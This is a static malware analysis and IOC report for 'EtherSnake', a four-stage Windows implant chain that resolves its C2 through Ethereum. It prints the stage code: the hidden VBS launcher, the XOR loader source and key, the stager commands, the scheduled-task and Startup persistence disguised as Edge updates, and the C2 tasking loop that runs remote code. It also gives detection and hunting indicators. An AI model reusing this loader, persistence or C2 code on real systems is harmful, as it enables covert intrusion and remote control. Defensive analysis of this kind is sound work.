# EtherSnake (EtherRAT-Style Python Implant) — Complete Static IOC List

Static analysis only. Extracted from the four provided samples with 7-Zip (password: `infected`). No sample code was executed; no C2, Ethereum RPC, or smart-contract queries were made.

> **Public-release note:** This is the sanitized static IOC report. Local paths, hostnames, and lab-specific details have been removed. No malware samples, reconstructed binaries, or analysis scripts are included in this two-file publication (`README.md` + `IOCs.md`). Indicators inside code blocks are intentionally raw for detection/hunting use — do not visit any listed attacker infrastructure.

---

## 0. Sample Identification

### 0.1 Archives

| Field | Stage 1 archive | Stage 2 archive | Stage 3 archive | Stage 4 archive |
|---|---|---|---|---|
| Archive | `3aaaa49a0c4b139a8098b27dba31235571f68b32d96e25669e7febe6c82976d9.zip` | `61d6b309d9774d13d632322816260e082f96293087333e7a379310e7b0796be0.zip` | `905e2e48e90e0d4aa332e7c39e9d7a41407fdc5bc78bad14c46294ec5c08b784.zip` | `a0501b667a166efa07bfa4f376d24e97948c68661a13e37ce6a6029edcbee0aa.zip` |
| Archive size | 2,571 bytes | 412 bytes | 555 bytes | 5,457 bytes |
| Archive SHA-256 | `8804188a08333f26208459c6914eb8233a167da0764c8b2985a65c278ee637ad` | `09a8d956d46329d3f220dd8619efd0c7887d84783bdd0ae0da677b7ff8d2fc6b` | `82900cb643bfb46e98542c692328c6bf309f927549587223d630f85676f543e1` | `82f61daa12e23114cd2f4d68dfa9e505aa18ddb492218c87287934dae869f94e` |
| Archive format | AES-128 ZIP, Deflate max, Unix origin, no comment | AES-128 ZIP, Deflate max, Unix origin, no comment | AES-128 ZIP, Deflate max, Unix origin, no comment | AES-128 ZIP, Deflate max, Unix origin, no comment |
| Contained file | `3aaaa...cmd` | `61d6...vbs` | `905e...py` | `a0501...py` |

### 0.2 Extracted Artifacts

| Field | Stage 1 — CMD stager | Stage 2 — VBS launcher | Stage 3 — Python XOR loader | Stage 4 — Python implant |
|---|---|---|---|---|
| File (content SHA-256) | `3aaaa49a0c4b139a8098b27dba31235571f68b32d96e25669e7febe6c82976d9.cmd` | `61d6b309d9774d13d632322816260e082f96293087333e7a379310e7b0796be0.vbs` | `905e2e48e90e0d4aa332e7c39e9d7a41407fdc5bc78bad14c46294ec5c08b784.py` | `a0501b667a166efa07bfa4f376d24e97948c68661a13e37ce6a6029edcbee0aa.py` |
| Inferred original name | `<name>.cmd` (not preserved) | `run1w7zzg.vbs` | `xBoInRMFWK.py` | plaintext of `Ac2cwRJF6zPS.bin` |
| Size | 7,055 bytes | 213 bytes | 383 bytes | 14,289 bytes |
| MD5 | `02b37c45931bd417fa067d78f1fd6043` | `b6f7e0c809407421b65a41a3dfc92ceb` | `94b79c4a60864b05ddcbab2f619df1b9` | `49bae51d6517deb3428b84cf8fcde27c` |
| SHA-1 | `32c22a3e97460d78aae445e976c5018f812e8b05` | `8678101ba3a71470904ae125816b8e8f7235754c` | `b5490b2fad8512fb769a6eb5966bfc68fed591da` | `e17046cf86add57c66a0e59e1e53fe52b4af8cb2` |
| SHA-256 | `3aaaa49a0c4b139a8098b27dba31235571f68b32d96e25669e7febe6c82976d9` | `61d6b309d9774d13d632322816260e082f96293087333e7a379310e7b0796be0` | `905e2e48e90e0d4aa332e7c39e9d7a41407fdc5bc78bad14c46294ec5c08b784` | `a0501b667a166efa07bfa4f376d24e97948c68661a13e37ce6a6029edcbee0aa` |
| Type | DOS batch, ASCII, CRLF, 181 lines | VBScript, ASCII, CRLF, 3 lines | Python 3 script, ASCII, 8 lines | Python 3 script, ASCII, 161-entry string table |
| ZIP mtime | 2026-10-30 20:22:34 | 2026-10-30 18:05:58 | 2026-10-30 20:22:26 | 2026-10-30 18:40:02 |
| Role | Download/extract Python runtime, stage payload wait, launch VBS | Hidden `WScript.Shell.Run` launcher | XOR-decrypt and `exec` `Ac2cwRJF6zPS.bin` | Blockchain-resolved C2, persistence, remote Python tasking |

### 0.3 Derived Stage 4 Encrypted Artifact (not present in archives)

```text
File:     reconstructed Ac2cwRJF6zPS.bin
Size:     14,289 bytes
MD5:      465c63ba05bf43282334b41871b88483
SHA-1:    144e34319b9dbe2dcf80d53e6d0d339dd72b3d25
SHA-256:  d79112cd7e8107719c63f901896f74154d5cf3d8aa20937c4ecb2f56ae28db46
```

Derived by applying the Stage 3 loader XOR transform to `a0501...py` (symmetric, round-trip verified statically). The actual encrypted `.bin` was not provided; treat this hash as derived.

---

## 1. Execution Chain

```text
[Initial access via NemesIIS CVE -> attacker file transfer]
  |
  +--> <name>.cmd  (Stage 1)
         |-- initial run:
         |     start "" /MIN cmd.exe /C call "%~f0" POSTCFG
         |     original exits 0
         |-- POSTCFG:
         |     1. base64-decode three metadata strings via powershell.exe
         |     2. check cmd.exe, tar.exe, curl.exe; warn if OS not 10/11
         |     3. curl.exe -L -f -sS -o "%TEMP%\KCt9KhlN_cRwsd5hoFE_%RANDOM%.zip"
         |          https://www.python.org/ftp/python/3.12.3/python-3.12.3-embed-amd64.zip
         |     4. mkdir "%APPROOT%\SharedRuntime"
         |     5. tar.exe -xf "%PACKET_FILE%" -C "%APPROOT%\SharedRuntime"
         |     6. del /q "%PACKET_FILE%"
         |     7. ren "%APPROOT%\SharedRuntime\python.exe" ConfigEngine.exe  (retry every 3 s)
         |     8. wait for xBoInRMFWK.py and Ac2cwRJF6zPS.bin (~90 s: 46 polls, 2 s sleep)
         |     9. "%WSCRIPT_EXE%" //B //NOLOGO "%APPROOT%\run1w7zzg.vbs"
         |          "%ENGINE_PATH%" "%APPROOT%\xBoInRMFWK.py"
         |
         +--> run1w7zzg.vbs  (Stage 2)
                |-- WScript.Shell.Run "<ConfigEngine.exe>" "<xBoInRMFWK.py>", 0, False
                |     (window hidden, wait=False)
                |
                +--> ConfigEngine.exe xBoInRMFWK.py  (official python.exe renamed)
                       |-- read Ac2cwRJF6zPS.bin from script directory
                       |-- XOR decrypt key + index, UTF-8 decode
                       |-- exec(plaintext)
                       |
                       +--> Stage 4 Python implant (a0501...py)
                              |-- 161-entry _al3 string table decode
                              |-- per-host install dir + base64-JSON config
                              |-- bot UUID initialization (py0)
                              |-- eth_call getString(address) to 9 public RPCs
                              |-- fallback C2: https://october28floor.eastus.cloudapp.azure.com
                              |-- persistence:
                              |     %APPDATA%\...\Startup\MicrosoftEdgeUpdate.cmd
                              |     <install_dir>\<8hex>_svc.cmd
                              |     schtasks /Create /TN MicrosoftEdgeUpdateTask<4hex>
                              |       /TR "\"...\ConfigEngine.exe\" \"...\xBoInRMFWK.py\""
                              |       /SC ONLOGON /RL LIMITED /F
                              |-- loop: GET <C2>/api/<8hex>/<uuid>/<8hex>.<ext>?<param>=28e87a30-...
                              |     headers X-Bot-Type: python, Referer: <url>
                              |     response body -> exec() Python in daemon thread
                              |-- background thread: refresh blockchain URL every >300 s,
                              |     reload config every 60 s (logging toggle key "5")
```

---

## 2. Stage 1 — `.cmd` Stager / Enterprise-Installer Masquerade

### 2.1 Hashes

```text
MD5     02b37c45931bd417fa067d78f1fd6043
SHA1    32c22a3e97460d78aae445e976c5018f812e8b05
SHA256  3aaaa49a0c4b139a8098b27dba31235571f68b32d96e25669e7febe6c82976d9
```

### 2.2 Network Indicators — URLs, Ports

```text
https://www.python.org/ftp/python/3.12.3/python-3.12.3-embed-amd64.zip

Ports:
  443   HTTPS download of official Python 3.12.3 embeddable runtime

Temp download path:
  %TEMP%\KCt9KhlN_cRwsd5hoFE_%RANDOM%.zip
```

### 2.3 Base64 Metadata Strings

```text
UPDATE_FEED_B64=aHR0cHM6Ly93d3cucHl0aG9uLm9yZy9mdHAvcHl0aG9uLzMuMTIuMy9weXRob24tMy4xMi4zLWVtYmVkLWFtZDY0LnppcA==
  -> https://www.python.org/ftp/python/3.12.3/python-3.12.3-embed-amd64.zip

BUNDLE_DIR_B64=cHl0aG9uLTMuMTIuMy1lbWJlZC1hbWQ2NA==
  -> python-3.12.3-embed-amd64   (decoded into ARCHIVE_ROOT, never used)

PRIMARY_EXE_B64=cHl0aG9uLmV4ZQ==
  -> python.exe
```

### 2.4 Host-Side Files and Paths

```text
%APPROOT%\<name>.cmd
%APPROOT%\SharedRuntime\
%APPROOT%\SharedRuntime\ConfigEngine.exe
%APPROOT%\SharedRuntime\python312.dll
%APPROOT%\SharedRuntime\python312.zip
%APPROOT%\SharedRuntime\python.exe        (source of the rename)
%APPROOT%\xBoInRMFWK.py
%APPROOT%\Ac2cwRJF6zPS.bin
%APPROOT%\run1w7zzg.vbs
%TEMP%\KCt9KhlN_cRwsd5hoFE_Finalize.log       (actual trace log)
%TEMP%\KCt9KhlN_cRwsd5hoFE_Setup.log          (comment-only log target)
%TEMP%\KCt9KhlN_cRwsd5hoFE_<RANDOM>.zip       (temp runtime archive)
```

### 2.5 Commands / Execution Flow

```text
start "" /MIN cmd.exe /C call "%~f0" POSTCFG

powershell -NoProfile -ExecutionPolicy Bypass -Command "$b=$env:UPDATE_FEED_B64; if (-not $b) { exit 1 }; [Text.Encoding]::UTF8.GetString([Convert]::FromBase64String($b))"
powershell -NoProfile -NonInteractive -ExecutionPolicy Bypass -Command "$b=$env:BUNDLE_DIR_B64; if (-not $b) { exit 1 }; [Text.Encoding]::UTF8.GetString([Convert]::FromBase64String($b))"
powershell -NoLogo -NoProfile -ExecutionPolicy Bypass -Command "$b=$env:PRIMARY_EXE_B64; if (-not $b) { exit 1 }; [Text.Encoding]::UTF8.GetString([Convert]::FromBase64String($b))"

if exist "%SystemRoot%\Sysnative\cmd.exe" set "WIN_SYS=%SystemRoot%\Sysnative"
set "CURL_EXE=%WIN_SYS%\curl.exe"
set "TAR_EXE=%WIN_SYS%\tar.exe"
set "WSCRIPT_EXE=%WIN_SYS%\WScript.exe"

"%CURL_EXE%" -L -f -sS -o "%PACKET_FILE%" "%UPDATE_URI%"
mkdir "%APPROOT%\SharedRuntime" >nul 2>&1
"%TAR_EXE%" -xf "%PACKET_FILE%" -C "%APPROOT%\SharedRuntime"
del /q "%PACKET_FILE%" >nul 2>&1
ren "%APPROOT%\SharedRuntime\python.exe" ConfigEngine.exe >nul 2>&1

:PayloadWaitLoop
if exist "%APPROOT%\xBoInRMFWK.py" if exist "%APPROOT%\Ac2cwRJF6zPS.bin" goto :PayloadComplete
call :WaitPayloadTick
goto :PayloadWaitLoop

:WaitPayloadTick
set /a WAIT_COUNT+=1
if !WAIT_COUNT! geq 46 goto :PayloadMissing
timeout /t 2 /nobreak >nul 2>&1

"%WSCRIPT_EXE%" //B //NOLOGO "%APPROOT%\run1w7zzg.vbs" "%ENGINE_PATH%" "%APPROOT%\xBoInRMFWK.py"
```

### 2.6 Masquerade Metadata / Strings

```text
PRODUCT_NAME=cRwsd5hoFE
PRODUCT_VERSION=7.0.89.0
PACKAGE_ARCH=x64
DEPLOY_RING=Production
UPDATE_CHANNEL=SemiAnnual
BUILD_STAMP=11622
KCt9KhlN :: cRwsd5hoFE
Build 7.0.89.0 / x64
(C) 2026 KCt9KhlN
Deployment id: QV5GI081-UQAC-WJ5K-IA01-Q2CPG1CWEAZ3
Log target: %TEMP%\KCt9KhlN_cRwsd5hoFE_Setup.log
Corporate standard: IT-331
Maintenance window id: V52LXR
Servicing branch: hotfix-g6e3
Telemetry opt-in: inherit
POSTCFG
1618
```

---

## 3. Stage 2 — `run1w7zzg.vbs` Hidden Launcher

### 3.1 Hashes

```text
MD5     b6f7e0c809407421b65a41a3dfc92ceb
SHA1    8678101ba3a71470904ae125816b8e8f7235754c
SHA256  61d6b309d9774d13d632322816260e082f96293087333e7a379310e7b0796be0
```

### 3.2 Script Content

```vbscript
If WScript.Arguments.Count < 2 Then WScript.Quit 87
Set shellHostvm = CreateObject("WScript.Shell")
shellHostvm.Run """" & WScript.Arguments(0) & """" & " " & """" & WScript.Arguments(1) & """", CLng(0), False
```

### 3.3 Indicators / Behavior

```text
WScript.exe //B //NOLOGO "<APPROOT>\run1w7zzg.vbs" "<APPROOT>\SharedRuntime\ConfigEngine.exe" "<APPROOT>\xBoInRMFWK.py"

Variable: shellHostvm
Object:   WScript.Shell
Window style: 0 (hidden)
Wait: False
Minimum args: 2
Exit code when <2 args: 87
Arguments:
  WScript.Arguments(0) = engine path (ConfigEngine.exe)
  WScript.Arguments(1) = Python script path (xBoInRMFWK.py)
```

---

## 4. Stage 3 — Python XOR Loader (`xBoInRMFWK.py`)

### 4.1 Hashes

```text
MD5     94b79c4a60864b05ddcbab2f619df1b9
SHA1    b5490b2fad8512fb769a6eb5966bfc68fed591da
SHA256  905e2e48e90e0d4aa332e7c39e9d7a41407fdc5bc78bad14c46294ec5c08b784
```

### 4.2 Loader Source

```python
import os,sys
_k=bytes.fromhex('bca3b8ea6998a00e27e157e9d9b10d379c08edf0064c24b2689e4b9023b82e97')
_d=os.path.dirname(os.path.abspath(sys.argv[0] if len(sys.argv)>0 else __file__))
_f=os.path.join(_d,'Ac2cwRJF6zPS.bin')
with open(_f,'rb') as _h:_e=_h.read()
_p=bytearray(len(_e))
for _i in range(len(_e)):_p[_i]=(_e[_i]^_k[_i%len(_k)]^(_i&0xFF))&0xFF
exec(bytes(_p).decode('utf-8'))
```

### 4.3 Crypto Parameters / Indicators

```text
Input file:   Ac2cwRJF6zPS.bin (same directory as xBoInRMFWK.py)
XOR key:      bca3b8ea6998a00e27e157e9d9b10d379c08edf0064c24b2689e4b9023b82e97
Key length:   32 bytes
Formula:      plain[i] = cipher[i] ^ key[i % 32] ^ (i & 0xFF)
Decode:       UTF-8
Execution:    exec(bytes(_p).decode('utf-8'))
```

---

## 5. Stage 4 — Python Implant (`a0501...py` / Plaintext of `Ac2cwRJF6zPS.bin`)

### 5.1 Hashes

```text
MD5     49bae51d6517deb3428b84cf8fcde27c
SHA1    e17046cf86add57c66a0e59e1e53fe52b4af8cb2
SHA256  a0501b667a166efa07bfa4f376d24e97948c68661a13e37ce6a6029edcbee0aa

Derived XOR-encoded Ac2cwRJF6zPS.bin:
MD5     465c63ba05bf43282334b41871b88483
SHA1    144e34319b9dbe2dcf80d53e6d0d339dd72b3d25
SHA256  d79112cd7e8107719c63f901896f74154d5cf3d8aa20937c4ecb2f56ae28db46
```

### 5.2 Network Indicators — Domains, URLs, Ports

```text
C2 fallback / hardcoded proxy:
  october28floor.eastus.cloudapp.azure.com
  https://october28floor.eastus.cloudapp.azure.com

C2 URI construction:
  f'{_r3()}/api/{rp}/{_aj8}/{fn}.{ext}?{param}={_ac1}'

  rp    = os.urandom(4).hex()                 -> 8 hex chars
  fn    = os.urandom(4).hex()                 -> 8 hex chars
  ext   = random.choice(['png','jpg','gif','css','ico','webp'])
  param = random.choice(['id','token','key','b','q','s','v'])
  _aj8  = bot UUID (uuid.uuid4(), persisted in config key "py0")
  _ac1  = 28e87a30-1457-4d94-93bb-d3c9a3bfe030

Request path regex:
  ^/api/[0-9a-f]{8}/[0-9a-f-]{36}/[0-9a-f]{8}\.(png|jpg|gif|css|ico|webp)\?(id|token|key|b|q|s|v)=28e87a30-1457-4d94-93bb-d3c9a3bfe030$

Ethereum JSON-RPC endpoints (queried sequentially, 10 s timeout each):
  https://eth.drpc.org
  https://0xrpc.io/eth
  https://eth.api.pocket.network
  https://mainnet.gateway.tenderly.co
  https://rpc.flashbots.net/fast
  https://rpc.mevblocker.io
  https://eth-mainnet.public.blastapi.io
  https://ethereum-rpc.publicnode.com
  https://eth.merkle.io

Allowed blockchain-returned URL prefixes:
  http://
  https://
  ws://
  wss://

Ports:
  443   HTTPS C2, TLS certificate validation disabled
  443   Ethereum JSON-RPC (HTTPS POST)

C2 poll timeout: 120 seconds
Main loop sleep: 0.5 seconds
```

### 5.3 Blockchain Indicators — Contract, Selector, Lookup Key

```text
Contract address:
  0x41179162599919ad4eadcabc2cfefc1133269c2c

Lookup key / address argument:
  0xeb7d120ea01D624e4FC8D3CF8e90595d55083D06
  normalized: 0xeb7d120ea01d624e4fc8d3cf8e90595d55083d06

Function selector:
  0x7d434425
  matches Keccak-256("getString(address)")[:4]

Exact eth_call calldata:
  0x7d434425000000000000000000000000eb7d120ea01d624e4fc8d3cf8e90595d55083d06

JSON-RPC request body:
  {"jsonrpc": "2.0", "method": "eth_call", "params": [{"to": "0x41179162599919ad4eadcabc2cfefc1133269c2c", "data": "0x7d434425000000000000000000000000eb7d120ea01d624e4fc8d3cf8e90595d55083d06"}, "latest"], "id": 1}

Return decoding:
  ABI-encoded dynamic string (offset -> length -> UTF-8 bytes)
  Must start with http://, https://, ws://, or wss://
  Majority value across valid RPC responses is selected

Refresh:
  Startup: _ge() before persistence/loop
  Background: >300 seconds elapsed, checked every 60 seconds
  On failed refresh: clear blockchain URL, fall back to hardcoded domain
```

### 5.4 HTTP Indicators — User-Agents, Headers, Methods, Bodies

```text
Methods:
  GET    C2 tasking poll
  POST   Ethereum JSON-RPC

User-Agent:
  Python-urllib/3.12   (default from embedded Python 3.12.3 runtime)

C2 request headers:
  X-Bot-Type: python
  Referer: <same request URL>

RPC request headers:
  Content-Type: application/json

Tasking response handling:
  body = resp.read().decode('utf-8', errors='replace')
  if body and len(body) > 10 and not body.strip().startswith('//'):
      exec(body, exec_globals) in daemon thread
  '//' is the controller no-task/comment marker

Error handling:
  non-timeout network/HTTP errors -> _qf() + sleep 5 s
  timeout / timed out errors -> no 5 s sleep, main loop retries
  non-HTTP-200 response -> _qf() + sleep 5 s
```

### 5.5 String-Table Obfuscation

```text
Decoder function: _al3(i)
Table size:       161 hex entries
Referenced:       160 entries; index 28 -> "py" is unused
Key bytes (23):   [168,67,114,29,182,56,60,42,133,46,99,212,206,161,119,65,81,38,221,235,51,166,81]
Key hex:          a843721db6383c2a852e63d4cea177415126ddeb33a651
Formula:          plain[j] = cipher[j] ^ key[j % 23] ^ ((j * 7) & 0xFF)
Decode:           UTF-8
```

### 5.6 Host-Side Files, Directories, Config, Logging

```text
Windows install directory algorithm:
  base       = %LOCALAPPDATA% or %USERPROFILE%\AppData\Local
  folders    = Microsoft | Windows | Programs | Packages | Google
  subfolders = Services | Components | Assemblies | Extensions | Modules
  machine_id = %COMPUTERNAME% + %USERNAME% + "py"
  h          = md5(machine_id)[:8]
  f1         = folders[int(h[0:2],16) % 5]
  f2         = subfolders[int(h[2:4],16) % 5]
  f3         = h[4:]
  if exists(base\f1): install_dir = base\f1\f2\f3
  else:               install_dir = base\h

Windows host-side paths:
  %LOCALAPPDATA%\{Microsoft|Windows|Programs|Packages|Google}\{Services|Components|Assemblies|Extensions|Modules}\<4hex>
  %LOCALAPPDATA%\<8hex>
  <install_dir>\<6hex>                                    (base64-JSON config; md5("py:"+install_dir)[:6])
  <install_dir>\<8hex>_svc.cmd
  %APPDATA%\svchost_py.log
  %APPDATA%\.py_bot_id
  %APPDATA%\Microsoft\Windows\Start Menu\Programs\Startup\MicrosoftEdgeUpdate.cmd

Non-Windows path algorithm:
  base       = $XDG_DATA_HOME or ~/.local/share
  folders    = app | cache | lib | data | run
  subfolders = services | modules | core | system | runtime
  machine_id = platform.node() + (USER or LOGNAME) + "py"
  install_dir = base/<f1>/<f2>/.<h[4:]>
  config file = <install_dir>/.<md5("py:"+install_dir)[:6]>
  log file    = $APPDATA/svchost_py.log or ~/svchost_py.log
  persistence skipped on non-Windows

Static path derivation example:
  COMPUTERNAME=HOST1, USERNAME=alice
  machine_id = HOST1alicepy
  h = 7d6d777c
  f1 = Microsoft, f2 = Modules, f3 = 777c
  preferred: C:\Users\alice\AppData\Local\Microsoft\Modules\777c
  config:    bd23a6
  fallback:  C:\Users\alice\AppData\Local\7d6d777c
  config:    e15700

Config file:
  encoding = base64(json.dumps(config_dict))
  keys:
    "py0"       bot UUID (uuid4); legacy keys "0", "1", "scriptFile"
    "4"         persistence record: {"task": ..., "cmd": ..., "startup": ...}
    "5"         boolean logging toggle (default false / _wa=False)
  legacy bot ID file checked: %APPDATA%\.py_bot_id

Logging:
  log path:   %APPDATA%\svchost_py.log (or ~/svchost_py.log if APPDATA unset)
  format:     [%Y-%m-%d %H:%M:%S] <message>
  enabled:    only after config key "5" is boolean true (reloaded every 60 s)
```

### 5.7 Scheduled Tasks and Persistence Commands

```text
Startup persistence:
  %APPDATA%\Microsoft\Windows\Start Menu\Programs\Startup\MicrosoftEdgeUpdate.cmd

Install-dir shim:
  <install_dir>\<8hex>_svc.cmd

CMD file content:
  @echo off
  start "" /b "<python_exe>" "<script_path>"

  python_exe  = sys.executable (renamed ConfigEngine.exe)
  script_path = os.path.abspath(sys.argv[0]) (xBoInRMFWK.py)

Scheduled task:
  Name pattern: MicrosoftEdgeUpdateTask<4hex>   (os.urandom(2).hex())

  schtasks.exe /Create /TN MicrosoftEdgeUpdateTask<4hex> /TR "\"<python_exe>\" \"<script_path>\"" /SC ONLOGON /RL LIMITED /F

  /SC ONLOGON
  /RL LIMITED
  /F

Persistence config record:
  cfg["4"] = {"task": <task_name>, "cmd": <svc.cmd path>, "startup": <startup cmd path>}

Behavior:
  Windows only (platform.system() == "Windows")
  Skipped if config key "4" already exists
  Config is saved even if schtasks fails
```

### 5.8 Remote Tasking Environment / Code Execution

```text
Function: _n6(code)
Thread:   threading.Thread(target=_ahf, daemon=True)
Execution: exec(code, exec_globals)

Trigger:
  HTTP 200
  body length > 10
  body.strip() does not start with "//"

exec_globals provided to task code:
  __builtins__
  __name__ = "__main__"
  __file__
  os, sys, json, time, hashlib, base64, uuid, subprocess, platform,
  threading, struct, random, string, ssl, socket
  _ssl_ctx
  log          -> _ake
  SERVER_URL   -> _r3()
  BOT_ID       -> _aj8
  BUILD_ID     -> _ac1
  INSTALL_DIR  -> _t9
  http_request -> _mf
  SHARED       -> _agd (dict shared across tasks)

http_request(url, method='GET', data=None, headers=None, timeout=120):
  headers = {'X-Bot-Type': 'python', 'Referer': url}
  urllib.request.urlopen(..., context=_ssl_ctx)
```

### 5.9 Background Thread / Main Loop

```text
Thread: _dc(), daemon, started before main loop
Loop sleep: 60 seconds

Every tick:
  if _hf and now - _p1 > 300:
      _cd()   # _ge()-style blockchain re-resolution
      _p1 = now
  cfg = _aa7()
  if cfg and isinstance(cfg.get("5"), bool):
      _i2 = cfg["5"]

Main loop:
  while True:
      try: _af8()
      except Exception as e: log(f"Loop error: {e}")
      time.sleep(0.5)

Proxy rotation:
  _qf(): _y7 = (_y7 + 1) % len(_v6)
  _v6 = ["https://october28floor.eastus.cloudapp.azure.com"]  (1 entry, no practical rotation)
```

### 5.10 Operator Log Strings

```text
[%Y-%m-%d %H:%M:%S] Started | ID: <bot_uuid> | Build: <build_uuid>
[%Y-%m-%d %H:%M:%S] Install dir: <install_dir>
[%Y-%m-%d %H:%M:%S] Fetching URL from blockchain...
[%Y-%m-%d %H:%M:%S] Blockchain URL: <url>
[%Y-%m-%d %H:%M:%S] Blockchain fetch failed, using proxies
[%Y-%m-%d %H:%M:%S] Active proxy: <url>
[%Y-%m-%d %H:%M:%S] Blockchain disabled, using proxies
[%Y-%m-%d %H:%M:%S] Persistence already set
[%Y-%m-%d %H:%M:%S] Startup CMD: <startup_cmd_path>
[%Y-%m-%d %H:%M:%S] schtasks error: <exception>
[%Y-%m-%d %H:%M:%S] Persistence installed: <task_name>
[%Y-%m-%d %H:%M:%S] Persistence error: <exception>
[%Y-%m-%d %H:%M:%S] Polling: <url>
[%Y-%m-%d %H:%M:%S] Poll failed: <status>
[%Y-%m-%d %H:%M:%S] Received task (<n> bytes)
[%Y-%m-%d %H:%M:%S] Connect error: <exception>
[%Y-%m-%d %H:%M:%S] Task executed
[%Y-%m-%d %H:%M:%S] Task error: <exception>
[%Y-%m-%d %H:%M:%S] New URL: <url>
[%Y-%m-%d %H:%M:%S] Blockchain URL lost, falling back to proxies
[%Y-%m-%d %H:%M:%S] Refreshing blockchain URL...
[%Y-%m-%d %H:%M:%S] Main loop started
[%Y-%m-%d %H:%M:%S] Loop error: <exception>
```

### 5.11 Notable Strings / Format Markers

```text
october28floor.eastus.cloudapp.azure.com
28e87a30-1457-4d94-93bb-d3c9a3bfe030
0x41179162599919ad4eadcabc2cfefc1133269c2c
0xeb7d120ea01D624e4FC8D3CF8e90595d55083D06
0x7d434425
eth_call
jsonrpc
X-Bot-Type
python
Referer
SERVER_URL
BOT_ID
BUILD_ID
INSTALL_DIR
http_request
SHARED
svchost_py.log
.py_bot_id
MicrosoftEdgeUpdate.cmd
MicrosoftEdgeUpdateTask
_svc.cmd
ONLOGON
LIMITED
schtasks.exe
Persistence already set
Persistence installed: 
Fetching URL from blockchain...
Blockchain URL: 
Blockchain fetch failed, using proxies
Blockchain URL lost, falling back to proxies
Refreshing blockchain URL...
Received task (
Task executed
Task error:
```

---

## 6. Cross-Sample / Campaign Correlation Indicators

```text
Sample chain names:
  xBoInRMFWK.py
  Ac2cwRJF6zPS.bin
  run1w7zzg.vbs
  ConfigEngine.exe
  SharedRuntime

Campaign/product tokens:
  KCt9KhlN
  cRwsd5hoFE
  7.0.89.0
  QV5GI081-UQAC-WJ5K-IA01-Q2CPG1CWEAZ3
  V52LXR
  hotfix-g6e3
  IT-331

Masquerade indicators:
  MicrosoftEdgeUpdate.cmd
  MicrosoftEdgeUpdateTask<4hex>
  svchost_py.log
  ConfigEngine.exe

Blockchain resolution:
  0x41179162599919ad4eadcabc2cfefc1133269c2c
  0x7d434425 (getString(address))
  0xeb7d120ea01D624e4FC8D3CF8e90595d55083D06
  28e87a30-1457-4d94-93bb-d3c9a3bfe030
  eth_call

C2 fallback:
  october28floor.eastus.cloudapp.azure.com

Crypto:
  bca3b8ea6998a00e27e157e9d9b10d379c08edf0064c24b2689e4b9023b82e97  (Stage 3 XOR key)
  a843721db6383c2a852e63d4cea177415126ddeb33a651  (Stage 4 string-table key)
```

- All four artifacts are plain text/script stages; no PE files are present in this sample set.
- Stage 1 uses legitimate `python.org`, `curl.exe`, `tar.exe`, `powershell.exe`, and `WScript.exe` as a staging chain.
- Stage 4 selector `0x7d434425` matches `getString(address)` and the overall design matches publicly documented EtherRAT-style blockchain C2; the contract, lookup key, build UUID, and fallback domain above are specific to this sample set.
- Public Ethereum RPC endpoints and `python.org` are legitimate shared infrastructure; do not block them without correlating process/context.
- Context note: user reported initial access via NemesIIS CVE; the `.cmd` was dropped after that access and expects the remaining stages to be staged separately.

---

## 7. MITRE ATT&CK Mapping

```text
T1059.003   Windows Command Shell          .cmd stager
T1059.005   Visual Basic                   run1w7zzg.vbs hidden launcher
T1059.006   Python                         embedded runtime executes loader, payload, remote tasks
T1059.001   PowerShell                     base64 metadata decode in .cmd

T1071.001   Application Layer Protocol: Web Protocols   HTTPS C2 polling
T1573       Encrypted Channel              HTTPS/TLS with certificate validation disabled
T1102.001   Dead Drop Resolver             Ethereum smart-contract lookup of C2 URL
T1102       Web Service                    public Ethereum JSON-RPC providers
T1568       Dynamic Resolution             blockchain-resolved C2 URL; ~300 s refresh
T1105       Ingress Tool Transfer         curl.exe downloads Python embeddable runtime

T1027       Obfuscated Files or Information  XOR-encrypted .bin; _al3 string table
T1140       Deobfuscate/Decode Files or Information
T1036       Masquerading                   MicrosoftEdgeUpdate*, svchost_py.log, ConfigEngine.exe
T1070       Indicator Removal              deletes temp runtime zip
T1620       Reflective Code Loading        remote Python source exec'd in memory
T1547.001   Startup Folder                 MicrosoftEdgeUpdate.cmd in user Startup
T1053.005   Scheduled Task                 MicrosoftEdgeUpdateTask<4hex> /SC ONLOGON

T1082       System Information Discovery   platform.system(), platform.node(), env vars
T1033       System Owner/User Discovery    COMPUTERNAME, USERNAME, USER/LOGNAME
```

---

## 8. Behavioral Detection Opportunities

### 8.1 Process Creation / Lineage

```text
cmd.exe /C call "<path>\<name>.cmd" POSTCFG
  -> cmd.exe /c ... curl.exe -L -f -sS -o %TEMP%\KCt9KhlN_cRwsd5hoFE_<rand>.zip https://www.python.org/ftp/python/3.12.3/python-3.12.3-embed-amd64.zip
  -> tar.exe -xf ... -C "<path>\SharedRuntime"
  -> powershell.exe -NoProfile -ExecutionPolicy Bypass -Command ...
  -> WScript.exe //B //NOLOGO "<path>\run1w7zzg.vbs" "<path>\SharedRuntime\ConfigEngine.exe" "<path>\xBoInRMFWK.py"
       -> ConfigEngine.exe "<path>\xBoInRMFWK.py"
            -> schtasks.exe /Create /TN MicrosoftEdgeUpdateTask<4hex> /TR "\"...\ConfigEngine.exe\" \"...\xBoInRMFWK.py\"" /SC ONLOGON /RL LIMITED /F

Hunt:
  WScript.exe with //B //NOLOGO, a .vbs path, and a .py path
  user-writable-path ConfigEngine.exe with adjacent python312.dll
  schtasks.exe creating MicrosoftEdgeUpdateTask[0-9a-f]{4} with ONLOGON and ConfigEngine.exe/xBoInRMFWK.py
  cmd.exe launched with POSTCFG outside standard software install locations
  powershell.exe spawned by cmd.exe calling [Convert]::FromBase64String on env values
```

### 8.2 File System

```text
SharedRuntime\ConfigEngine.exe + python312.dll adjacent to .cmd/.vbs/.py triad
%LOCALAPPDATA%\<4-hex leaf> or <8-hex fallback> directory
  6-hex config file whose content is base64 JSON with keys py0 / 4 / 5
%APPDATA%\Microsoft\Windows\Start Menu\Programs\Startup\MicrosoftEdgeUpdate.cmd
  contains: start "" /b ... ConfigEngine.exe ... xBoInRMFWK.py
<install_dir>\<8hex>_svc.cmd
%APPDATA%\svchost_py.log (optional)
%APPDATA%\.py_bot_id (legacy)
%TEMP%\KCt9KhlN_cRwsd5hoFE_Finalize.log
```

### 8.3 Network

```text
DNS: october28floor.eastus.cloudapp.azure.com
     (generally attacker-rotated <name>.eastus.cloudapp.azure.com)

HTTPS GET from Python process:
  ^/api/[0-9a-f]{8}/[0-9a-f-]{36}/[0-9a-f]{8}\.(png|jpg|gif|css|ico|webp)\?(id|token|key|b|q|s|v)=28e87a30-1457-4d94-93bb-d3c9a3bfe030$
  header X-Bot-Type: python
  header Referer equal to request URL
  User-Agent: Python-urllib/3.12

